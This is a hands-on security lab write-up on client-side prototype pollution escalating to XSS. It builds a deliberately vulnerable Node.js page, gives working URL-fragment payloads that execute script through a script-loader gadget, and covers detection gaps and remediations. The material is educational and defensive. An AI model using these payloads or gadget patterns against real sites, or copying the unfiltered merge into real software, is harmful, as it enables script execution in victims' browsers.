# Lab: Prototype Pollution to XSS

Build a forty-line vulnerable web page, poison `Object.prototype` through its preferences merge, and watch an unrelated script loader turn that inherited property into script execution in a real browser.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

**Module:** Client-Side Attacks · **Target:** self-hosted Node.js page (`app.js`, written below) · **Difficulty:** Advanced · **Time:** ~45 min · **OWASP:** A03:2021

---

## Objective

Prove a complete client-side prototype pollution chain without a heavyweight target application. By the end you will have:

1. Identified the **source** — a JSON blob taken from the URL fragment.
2. Identified the **sink** — a recursive `merge()` that iterates keys with `for...in` and assigns them without filtering.
3. Confirmed the pollution in isolation, before any exploitation, by reading `({}).transport_url` from a fresh object.
4. Located a **gadget** — a script loader that reads an optional property the application never sets.
5. Fired `alert(document.domain)` in Chromium and captured the dialog.
6. Re-run the same payload against three different hardening measures and shown which ones actually stop it.

Writing the target yourself puts the source, the sink and the gadget on one screen; the same shape is what you hunt for in a 400 KB minified bundle.

## Prerequisites

- Node.js on the host. This lab was verified on **Node v24.18.0**; anything from v14 upward behaves the same for the parts that matter.
- A Chromium-based browser or Firefox. The captured evidence below came from Chromium driven by Playwright.
- Comfort reading JavaScript object semantics — specifically the difference between an own property and an inherited one.
- Read [[Prototype-Pollution]] for the underlying mechanism and [[Prototype-Pollution-Gadgets]] for the gadget catalogue before starting. This lab is the hands-on companion to both.

> [!note] No Burp Suite required
> Burp Suite is **not installed on the authoring host**, and this lab does not need it — the entire
> chain lives in the browser, and the payload travels in the URL fragment, which never crosses the
> network. Browser DevTools is the only tool required.

## Environment Setup

### 1. Check the port is free

```bash
ss -ltnp | grep ':3000' || echo "port 3000 free"
```

If something answers, change every `3000` below to a free port. (This is the same discipline that forced [[Lab-DVWA-SQL-Injection]] onto port 8081 — port conflicts are the single most common reason a lab "does not work".)

### 2. Write the vulnerable application

```bash
mkdir -p ~/labs/proto-pollution && cd ~/labs/proto-pollution
```

Save the following as `app.js`. It is a complete, dependency-free HTTP server: no `npm install`, no framework, nothing to audit but the code in front of you.

```javascript
const http = require('http');

const PAGE = `<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Sticky Notes</title></head>
<body>
  <h1>Sticky Notes</h1>
  <p id="status">loading preferences...</p>
  <script src="/prefs.js"></script>
</body></html>`;

const CLIENT = `
// ---- SINK: recursive merge with no key filtering -----------------------
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === 'object' && source[key] !== null) {
      if (typeof target[key] !== 'object' || target[key] === null) target[key] = {};
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

// ---- SOURCE: user preferences carried in the URL fragment --------------
function readPrefs() {
  try { return JSON.parse(decodeURIComponent(location.hash.slice(1))); }
  catch (e) { return {}; }
}

const defaults = { theme: 'light', fontSize: 14 };
const config = merge(defaults, readPrefs());

// ---- GADGET: optional override read off a plain object ----------------
function loadTelemetry() {
  const s = document.createElement('script');
  s.src = config.transport_url || '/telemetry.js';
  document.body.appendChild(s);
}

document.getElementById('status').textContent =
  'theme=' + config.theme + ' fontSize=' + config.fontSize;
loadTelemetry();
`;

http.createServer((req, res) => {
  if (req.url.startsWith('/prefs.js')) {
    res.writeHead(200, {'Content-Type': 'application/javascript'}); res.end(CLIENT);
  } else if (req.url.startsWith('/telemetry.js')) {
    res.writeHead(200, {'Content-Type': 'application/javascript'});
    res.end("console.log('telemetry loaded');");
  } else {
    res.writeHead(200, {'Content-Type': 'text/html; charset=utf-8'}); res.end(PAGE);
  }
}).listen(3000, '127.0.0.1', () => console.log('listening on http://127.0.0.1:3000/'));
```

> [!note] Why this shape is realistic
> Reading preferences out of the URL so they survive a share-link, merging them over defaults, and
> letting an optional config value override a telemetry endpoint are three things real applications
> do. The bug is that all three were written by people who never considered that `__proto__` is a
> legal JSON key.

### 3. Start it, bound to loopback only

```bash
node app.js
```

```text
listening on http://127.0.0.1:3000/
```

### 4. Verify it is up

```bash
curl -s http://127.0.0.1:3000/ | head -5
```

```text
<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Sticky Notes</title></head>
<body>
  <h1>Sticky Notes</h1>
  <p id="status">loading preferences...</p>
```

Open `http://127.0.0.1:3000/` in the browser. The status line should read `theme=light fontSize=14`, and the Network tab should show `/telemetry.js` being fetched.

---

## Walkthrough

### Step 1 — Confirm the parser hands `__proto__` to the merge as an own key

Before touching the browser, prove the premise in isolation. `JSON.parse` does **not** treat `__proto__` as the setter it is in object literal syntax — it creates a genuine own, enumerable property. That is precisely what makes JSON a prototype-pollution source.

```bash
node -e '
const prefs = JSON.parse(`{"theme":"dark","__proto__":{"transport_url":"data:,alert(document.domain)"}}`);
console.log("own keys of prefs      :", Object.keys(prefs));
console.log("__proto__ is own key?  :", Object.prototype.hasOwnProperty.call(prefs, "__proto__"));
'
```

```text
own keys of prefs      : [ 'theme', '__proto__' ]
__proto__ is own key?  : true
```

An own enumerable key is exactly what `for (const key in source)` will iterate.

### Step 2 — Confirm the merge writes it onto the shared prototype

```bash
node -e '
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object" && source[key] !== null) {
      if (typeof target[key] !== "object" || target[key] === null) target[key] = {};
      merge(target[key], source[key]);
    } else { target[key] = source[key]; }
  }
  return target;
}
const prefs = JSON.parse(`{"theme":"dark","__proto__":{"transport_url":"data:,alert(document.domain)"}}`);
console.log("({}).transport_url before:", ({}).transport_url);
const config = merge({ theme: "light" }, prefs);
console.log("({}).transport_url after :", ({}).transport_url);
console.log("config.theme             :", config.theme);
console.log("own property on config?  :", Object.prototype.hasOwnProperty.call(config, "transport_url"));
'
```

```text
({}).transport_url before: undefined
({}).transport_url after : data:,alert(document.domain)
config.theme             : dark
own property on config?  : false
```

Read the last two lines carefully, because they are the whole vulnerability:

- `config.transport_url` now resolves to the attacker's string, **but it is not an own property of `config`**. It was never written to `config` at all. It was written to `Object.prototype`, and `config` inherits it — along with every other plain object created anywhere in the page.
- The merge recursed into `target["__proto__"]`, which is not a fresh object but `Object.prototype` itself, and the `typeof target[key] === 'object'` guard happily accepted it.

The blast radius is global. Any code anywhere on the page that reads an unset property named `transport_url` from any object now receives the attacker's value.

### Step 3 — Build the URL-encoded payload

The fragment must survive URL parsing, so percent-encode the JSON:

```bash
python3 -c "
import urllib.parse
p='{\"__proto__\":{\"transport_url\":\"data:,alert(document.domain)\"}}'
print('http://127.0.0.1:3000/#'+urllib.parse.quote(p, safe=''))
"
```

```text
http://127.0.0.1:3000/#%7B%22__proto__%22%3A%7B%22transport_url%22%3A%22data%3A%2Calert%28document.domain%29%22%7D%7D
```

The corresponding request that actually leaves the browser is the plain page load — note the fragment is absent, which matters for [detection](#detection):

```http
GET / HTTP/1.1
Host: 127.0.0.1:3000
User-Agent: Mozilla/5.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Connection: close
```

### Step 4 — Fire the chain in the browser

Navigate to the URL from step 3. Captured from Chromium:

```text
Page URL: http://127.0.0.1:3000/#%7B%22__proto__%22%3A%7B%22transport_url%22%3A%22data%3A%2Calert%28document.domain%29%22%7D%7D
Modal state: ["alert" dialog with message "127.0.0.1"]
```

`document.domain` evaluated to `127.0.0.1`, proving the script ran **in the page's origin**. The gadget did the work: `config.transport_url` was `undefined` before the pollution, so `loadTelemetry()` would have fetched `/telemetry.js`; afterwards it resolved to a `data:` URL whose body the browser executed as same-origin script.

### Step 5 — Prove it without a modal

Dialogs are awkward evidence and are suppressed in some contexts. Swap the payload for a `console.log`:

```bash
python3 -c "
import urllib.parse
p='{\"__proto__\":{\"transport_url\":\"data:,console.log(\'PWNED on \'+document.domain)\"}}'
print('http://127.0.0.1:3000/#'+urllib.parse.quote(p, safe=''))
"
```

Loading that URL produced, in the browser console:

```text
[LOG] PWNED on 127.0.0.1
```

And evaluating a probe expression in the same page afterwards:

```json
{
  "polluted": "data:,console.log('PWNED on '+document.domain)",
  "isOwn": false,
  "status": "theme=light fontSize=14"
}
```

Three details worth pausing on:

- `polluted` is read from a **freshly created** `{}` — the object literal in the DevTools console, which has nothing to do with the page's `config`. The pollution is process-wide.
- `isOwn` is `false`, confirming the value lives on the prototype.
- `status` still reads `theme=light`, because this payload set no `theme` key. **The application looks completely normal.** Prototype pollution has no visible symptom; a user would never notice.

### Step 6 — Recognise the pattern in real code

Any of these lines is exploitable the moment `Object.prototype` is writable:

```javascript
script.src   = options.transport_url || '/default.js';   // this lab
element.innerHTML = opts.template     || '';             // template gadget
$.ajax({ url: cfg.url, ...cfg });                        // option-bag gadget
new Function(config.hook || 'return')();                 // direct code sink
document.write(settings.banner || '');                   // legacy sink
```

The common shape is `x.someProperty || fallback`, where `someProperty` is optional. Optionality is what makes a gadget: if the application always set the property itself, the inherited value would be shadowed and never read. See [[Prototype-Pollution-Gadgets]] for the full taxonomy, and [[DOM-Clobbering]] for the closely related trick of forging those properties through HTML rather than JavaScript.

---

## Expected Result

> [!success] Chain confirmed
> A URL fragment containing `{"__proto__":{"transport_url":"data:,alert(document.domain)"}}` caused
> Chromium to raise an **`alert` dialog reading `127.0.0.1`**, and a `console.log` variant of the same
> payload produced **`PWNED on 127.0.0.1`** in the console. A fresh `{}` evaluated in the page
> afterwards returned `transport_url = "data:,console.log('PWNED on '+document.domain)"` with
> `hasOwnProperty` false — proving the write landed on `Object.prototype`, not on any application
> object. Script execution in the page origin from a URL the attacker fully controls is
> stored-nowhere, server-invisible XSS.

## Detection

This is the uncomfortable part, and it is why the vulnerability class matters out of proportion to its complexity.

| Telemetry source | What it sees |
| --- | --- |
| Web server access log | `GET / HTTP/1.1 200` — nothing else. **The fragment is never sent.** |
| WAF / reverse proxy | Nothing. It inspects requests, and the payload is not in the request. |
| CSP violation report | Nothing, unless a CSP exists that blocks the gadget's sink. |
| Browser console | The gadget's own output, if the payload is noisy. Silent payloads leave nothing. |
| CDN / edge log | Nothing. Same reason as the access log. |

Confirm it yourself: run the attack against the lab server and inspect its output. The server prints one line for the page load and one for `prefs.js`, identical to a benign visit.

That leaves three practical detection routes, none of which is log-based:

- **Client-side error and RUM telemetry.** A polluted prototype breaks unrelated code — `for...in` loops seeing unexpected keys, libraries reading properties they never set. A spike in odd `TypeError`s from one page is a real signal.
- **Runtime canaries.** Freeze the prototype (below) and report the strict-mode `TypeError`, or register a getter on `Object.prototype` for a name your app never uses and alert when it is read.
- **Source review.** Grep the bundle for recursive merge, `extend`, `deepMerge`, `set(obj, path, value)` and query-string-to-object helpers, then check each for key filtering — see [[Source-to-Sink-Taint-Tracing]] and [[Node-JS-Sink-Taxonomy]].

For the server-side variant of the same bug — where the pollution reaches `child_process` options or a template engine and there *is* a server-side trace to find — see [[Server-Side-Prototype-Pollution]].

## Remediation

Three defences were tested against the exact payload from step 3. Two work, one works differently than people assume.

**1. Filter dangerous keys and iterate own properties only.** This is the fix that belongs in the merge itself.

```javascript
function safeMerge(target, source) {
  for (const key of Object.keys(source)) {                 // own enumerable keys only
    if (key === '__proto__' || key === 'constructor' || key === 'prototype') continue;
    if (typeof source[key] === 'object' && source[key] !== null) {
      if (typeof target[key] !== 'object' || target[key] === null) target[key] = Object.create(null);
      safeMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
```

```text
({}).transport_url : undefined
config.theme       : dark
```

The legitimate `theme` preference still applies; the pollution does not. Both halves matter — `Object.keys` alone is insufficient because `__proto__` *is* an own key here, and the deny-list alone is insufficient against `constructor.prototype` chains.

**2. Freeze the prototype at startup.** A blunt, application-wide backstop that requires no changes to the merge.

```javascript
Object.freeze(Object.prototype);   // first line of the entry bundle
```

```text
({}).transport_url : undefined
```

The write is silently discarded in sloppy mode and throws in strict mode — a useful alarm. Test thoroughly: some libraries legitimately extend built-in prototypes at load time and will break.

**3. Strip the key at parse time**, when the untrusted JSON is the only thing you control.

```javascript
const prefs = JSON.parse(raw, (k, v) => (k === '__proto__' ? undefined : v));
```

```text
reviver-stripped keys: []
```

Beyond the merge itself:

- **Prefer `Map` or `Object.create(null)`** for any dictionary keyed by user-controlled strings. A null-prototype object has no prototype to pollute and no inherited properties to read.
- **Run Node with `--disable-proto=throw`** to remove the `__proto__` accessor from `Object.prototype` entirely on the server side.
- **Fix the gadget too, not only the source.** Defence in depth means the script loader should validate `config.transport_url` against an allow-list of origins rather than trusting any string. A CSP with a strict `script-src` that omits `data:` would also have blocked this specific gadget — see [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] — though CSP does not fix the pollution, only this one route out of it.
- **Adopt [[Trusted-Types]]** where the gadget writes to a DOM XSS sink; it converts a silent injection into an enforced type error.

## Cleanup

```bash
# stop the server (Ctrl-C in its terminal, or:)
pkill -f 'node app.js'

# remove the lab directory
rm -rf ~/labs/proto-pollution
```

Then close the browser tab. A polluted prototype lives only in that page's JavaScript realm and dies with the tab — no database to reset, no container to remove. Reloading the same URL re-pollutes; loading `http://127.0.0.1:3000/` with no fragment gives a clean realm.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `EADDRINUSE` on `node app.js` | Port 3000 already taken. | Check with `ss -ltnp \| grep ':3000'`, then edit the port in `app.js`. |
| Status line shows the defaults and no alert fires | The fragment was mangled by the shell or the browser. | Rebuild it with the `python3` one-liner and paste the whole encoded string; do not hand-type the braces. |
| `({}).transport_url` is `undefined` in DevTools | You reloaded without the fragment, or DevTools is attached to a different frame. | Re-navigate to the full URL; confirm the frame selector in the console is the page, not an iframe. |
| Alert fires but shows `null` instead of `127.0.0.1` | The page was opened from `file://`. | Serve it over HTTP from `app.js`; `document.domain` is empty for file URLs. |
| The `data:` script does not execute | A CSP is present — either you added one, or an extension injected one. | Test in a clean profile; check the console for a CSP violation message naming the blocked URI. |
| Payload works in Node but not in the browser | `JSON.parse` threw and `readPrefs()` returned `{}`. | Check the fragment decodes to valid JSON: `decodeURIComponent(location.hash.slice(1))` in the console. |

## References

- PortSwigger Web Security Academy — Prototype pollution: <https://portswigger.net/web-security/prototype-pollution>
- PortSwigger Research — Server-side prototype pollution: <https://portswigger.net/research/server-side-prototype-pollution>
- CWE-1321: Improperly Controlled Modification of Object Prototype Attributes ('Prototype Pollution'): <https://cwe.mitre.org/data/definitions/1321.html>
- MDN — `Object.prototype.__proto__`: <https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Object/proto>
- MDN — `JSON.parse()` and the `reviver` parameter: <https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/JSON/parse>
- Node.js CLI documentation — `--disable-proto`: <https://nodejs.org/api/cli.html>
- OWASP Top 10 2021 — A03:2021 Injection: <https://owasp.org/Top10/A03_2021-Injection/>

## Related

- [[Prototype-Pollution]] — the mechanism this lab exercises, including the `constructor.prototype` variant the safe-merge deny-list also has to cover.
- [[Client-Side-Prototype-Pollution]] — how the same bug is found in real bundles, where the source is usually a query-string parser rather than hand-written JSON.
- [[Prototype-Pollution-Gadgets]] — the catalogue of `x.optionalProperty || fallback` patterns that convert an inert prototype write into impact.
- [[Server-Side-Prototype-Pollution]] — the Node.js variant, where the payload does reach the server and detection is actually possible.
- [[DOM-Clobbering]] — the sibling technique that forges the same optional properties using HTML markup instead of JavaScript.
- [[DOM-Based-Cross-Site-Scripting]] — the sink half of this chain, and the taxonomy of DOM sinks a gadget can terminate in.
- [[Trusted-Types]] — the browser control that turns the gadget's DOM write into an enforced type error.
- [[Lab-Juice-Shop-XSS-and-CSP]] — the same execution outcome reached through markup injection against a full application, with CSP in the way.
- [[Client-Side-Security-Review]] — the mini-project that applies this hunt across a whole JavaScript bundle rather than one file.
- [[Client-Side-Flashcards]] — recall drills for prototype pollution sources, sinks and gadgets.
- [[Practical-Labs/Lab-Template|Lab Template]] — the shared structure every lab in this folder follows.
